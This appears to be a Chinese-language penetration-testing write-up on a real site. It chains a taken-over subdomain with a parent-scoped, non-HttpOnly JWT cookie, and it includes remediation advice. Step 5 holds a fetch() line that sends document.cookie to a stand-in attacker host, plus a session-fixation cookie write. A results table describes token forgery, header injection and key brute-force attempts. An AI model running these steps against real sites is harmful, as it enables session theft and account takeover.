# 子域接管 × 父域作用域非 HttpOnly 认证 JWT → 跨子域会话窃取 / 会话固定

## 一、原理与前置

链条由两个独立缺陷叠加：

1. **父域作用域 + 非 HttpOnly 的认证 Cookie**：主站把登录 JWT 以 `accessToken` 形式下发，属性为
   `Domain=.<brand>.com; Path=/`，既无 `HttpOnly` 也无 `Secure`，且由前端 js-cookie 写入
   `document.cookie`（不是服务端 Set-Cookie 独占），因此 `*.{brand}.com` 下任何页面的 JS 都能读。
2. **同父域内存在已被第三方内容占用的子域**：`<app>.<saas>.<brand>.com` 的 DNS 还挂着，但托管的
   SaaS tenant 已释放/被他人注册，返回完全无关的第三方应用 → 该源上可执行任意 JS（由第三方页面
   承载，或 attacker 抢注后承载）。

两者叠加：已登录用户一旦访问该子域，`accessToken` 被读出外带 → 攻击者用
`Authorization: Bearer <accessToken>` 直连业务网关/用户微服务读取资料（账户接管）；同时子域可
回写同名 Cookie 覆盖父域 `accessToken`（会话固定）。

前置条件（缺一不成立）：
- 受害者已在同一浏览器登录主站（持有 `accessToken`）；
- 浏览器按 RFC6265 把 `Domain=.<brand>.com` 的 Cookie 也发给该子域；
- 子域确实由第三方内容承载且允许执行 JS（无 sandbox iframe）；
- 该 Cookie 确实是**认证凭据**，而不只是埋点/AB 分流 id。

## 二、复现步骤（每步都带判据）

> 全程 `curl -sk --noproxy '*'`，UA 用真实浏览器（Cloudflare 会按 UA 挑战）。本机有 TUN/fake-IP
> 时先确认真实出口，必要时 `--resolve` 钉真实 A。

### 1) 父域 Cookie 属性取证（决定跨子域可读性）

```bash
curl -sk --noproxy '*' -D - -o NUL "https://www.<brand>.com/" | grep -i '^set-cookie'
curl -sk --noproxy '*' -D - -o NUL "https://www.<brand>.com/account/login" | grep -i '^set-cookie'
```

期望形态（本例实测）：

```
Set-Cookie: udid=...; Max-Age=31536000; domain=investing.com; Path=/
Set-Cookie: smd=...;  Max-Age=1800;      domain=investing.com; Path=/
Set-Cookie: invab=...; Domain=investing.com; Path=/; Max-Age=31536000
Set-Cookie: accessToken=deleted; path=/; domain=investing.com      # /account/login 清理时
```

判据：`Domain=.<brand>.com`（或 `domain=<brand>.com`）+ **无 `HttpOnly`**。
注意：`udid/smd/invab` 这类埋点字段非 HttpOnly 只是弱面；必须定位到认证凭据那一枚
（登录后才下发的 `accessToken` / `token` / `session`）。

### 2) 子域已被第三方占用（注入面）

```bash
curl.exe -sk --noproxy '*' \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  -D hdr.txt -o body.html "https://<app>.<saas>.<brand>.com/"

head -5 hdr.txt
grep -oiE '<title>[^<]*</title>|<meta[^>]*name="?author"?[^>]*>' body.html
grep -oiE 'connect-src[^;]*' body.html hdr.txt
```

本例实测：

```
HTTP/1.1 200 OK, Content-Length: 14026
<title>Ajummanager (v5.0) </title>
<meta content="Ask Ajumma Corp." name="author">
CSP connect-src https://coco.ajummanager.com https://pool.ajummanager.com
```

判据（三条同时成立）：HTTP 200；title/author/根组件与品牌业务完全无关；CSP `connect-src`、
静态资源、WebSocket 端点全部指向同一个陌生第三方域。

**坑**：用默认 `curl` UA 常被打成 `403` + `Cf-Mitigated: challenge`，必须换浏览器 UA 重试，
否则会误判"子域未接管"。

### 3) 坐实该 Cookie 是前端 JS 写入的认证 JWT

拉主站 Next.js chunk / 登录链路 JS，按关键字定位：

```bash
grep -oE '.{80}accessToken.{120}' _app-*.js
grep -oE 'set\("accessToken".{0,160}' _app-*.js
grep -oE '.{60}jwtData.{120}' _app-*.js
```

本例命中（脱敏）：

```js
// 父域常量函数：恒返回 .investing.com
o = () => { ... return ".investing.com" }
// js-cookie 写 document.cookie
storeClientCookies(e) { iR.Tl.set("accessToken", this.accessToken, { domain: (0,iR.R2)(), path: "/", expires: e }) }
// login() 取 /investing.auth.Auth/Login 返回的 Token；jwtData() 按 "." 解析 JWT
```

判据：写入用的 domain 常量恒定返回**父域**；该字段值来自登录接口返回的 JWT（可离线按 `.` 切分
解 payload 看 `iss/user_id/exp`）。

### 4) 坐实它被当 Bearer 用（危害落点）

```bash
curl -sk --noproxy '*' -o sdk.js "https://<sdk-host>/sdk/prod/v1.js"
grep -oE '.{60}accessToken.{60}' sdk.js
grep -oE 'authorization=.{0,80}' sdk.js
```

本例：`t = $(e.cookie)` 取 `accessToken` → `context:{... accessToken:t.accessToken ...}` →
`fetchCreatives` 内 `s.authorization = \`Bearer ${o}\`` 发往 `https://endpoints.<brand>.com/billboard`
与 `/v2/creatives`。

判据：官方 SDK 从 `document.cookie` 读该字段后拼 `Bearer` 发给业务网关 —— 这就把"Cookie 泄露"
升级为"认证凭据泄露"。

### 5) 端到端验证（需受害者已登录的浏览器上下文）

在接管子域页面上下文执行外带：

```js
fetch('https://attacker.example/?c=' + encodeURIComponent(document.cookie))
// 期望 document.cookie 中包含 accessToken=<JWT>
```

再用窃得的 token 打业务网关：

```http
POST /billboard/v2/creatives HTTP/1.1
Host: endpoints.<brand>.com
content-type: application/json
authorization: Bearer <accessToken>

{"udid":"...","url":"https://www.<brand>.com/"}
```

用户资料落点：`/users/v1/user-data-profile`、`/users/v1/email`（接口清单可从
`/swagger/swagger.json` 未授权获取）。会话固定面：在该子域 `document.cookie = "accessToken=<attacker
token>; domain=.investing.com; path=/"` 即可覆盖父域值。

## 三、能力边界（本目标实测结论，务必先读）

本条是**配置级确认**，不是端到端窃取复现。已尝试并证否的路线：

| 路线 | 做法 | 结果 |
|------|------|------|
| 匿名 token 直接读 PII | 从 `__NEXT_DATA__.props.pageProps.runtimeConfig.accessToken` 取服务端签发的真实 HS256 匿名 JWT（431B，`iss=investing.com, user_id=0, jti=0`，2h） | `/users/v1/users?ids=1,2,3` 200 但仅 `{"id":"1","kind":"unknown"}`；`/users/v1/users/me`、`/users/v1/email`、`/users/v1/user-data-profile` → 400 `parameter X-User-Id ... Value: 0`；投影被裁剪，无邮箱/手机号 |
| 伪造 token | `alg=none` + 30 余个弱密钥 HS256 伪造 `user_id=1`，打 users / notification-settings / watchlist / warren-conversation | 全部 `401 {"message":"invalid auth data"}`（users 服务验签严格） |
| 头注入越权 | `X-User-Id: 1`、`x-user-id: 1`、`X-Original-User-Id: 1` | 边缘按 token 内 `user_id=0` 覆盖，错误回显 `Value: 0`，无法横向 |
| 离线爆破密钥 | 以真实 token 签名为基准做 HMAC-SHA256 比对，30,326 条候选（品牌/finbox/warren/nbs/endpoints 词根 + 年份 + 本地字典） | 无命中 |
| 端到端 document.cookie | 浏览器 MCP 打开接管子域 | `ERR_CERT_AUTHORITY_INVALID`（本环境 CA 不受信任），未完成；且接管点已被第三方应用占用，我方无 JS 注入位 |

结论口径：**配置级成立（父域作用域 + 非 HttpOnly + 确为认证 JWT + 子域被占），端到端不可由
攻击者独立完成**。报告中不得写成"已取得真实用户手机号/邮箱"。

## 四、常见失败/误判原因

1. 把 `Domain=.<brand>.com` 的埋点 Cookie 当会话凭据 → 必须找到登录后才下发、且被前端当 Bearer 用的那枚。
2. 403 / Cloudflare 挑战页被当成"子域未接管" → 换浏览器 UA；同区域兄弟子域可能本来就 403。
3. 把品牌正常采购的 SaaS 当接管 → 先 `dig +short CNAME` 核对 CNAME 目标的持有者。
4. 用未登录浏览器/无痕窗口做 `document.cookie` 演示 → 必须有受害者登录态。
5. 认为"接管即可任意写内容" → 已被第三方顶替时无注入位，只能通报 + 等 tenant 释放。
6. 只看前端源码就断言可利用 → 需再验证该 token 在目标微服务上确实被接受（本例 users 服务验签严格）。

## 五、修复建议

1. `accessToken` 改为 `HttpOnly; Secure; SameSite=Lax`，作用域收窄为 Host-Only 或独立认证域。
2. 清理/回收指向第三方 SaaS 的悬挂解析（含同族兄弟子域），建立 CNAME 巡检。
3. 用户微服务对匿名 token（`user_id=0`）返回最小投影，并严格忽略客户端传入的 `X-User-Id`（仅由边缘从已验签 token 注入）。

## 六、同族目标复用判据（四问全 yes 即同构）

1. 主站 `Set-Cookie` 是否出现 `Domain=.<brand>.com` 且**非 HttpOnly** 的认证类字段？
2. 该字段是否由前端 JS（js-cookie）读写，或被前端取出后作 `Authorization: Bearer` 发往 API？
3. 父域下是否存在任一子域已被第三方内容占用（200 + 内容无关 + CSP 指向陌生域）？
4. 该子域能否执行任意 JS（非 sandbox iframe、非纯静态下载页）？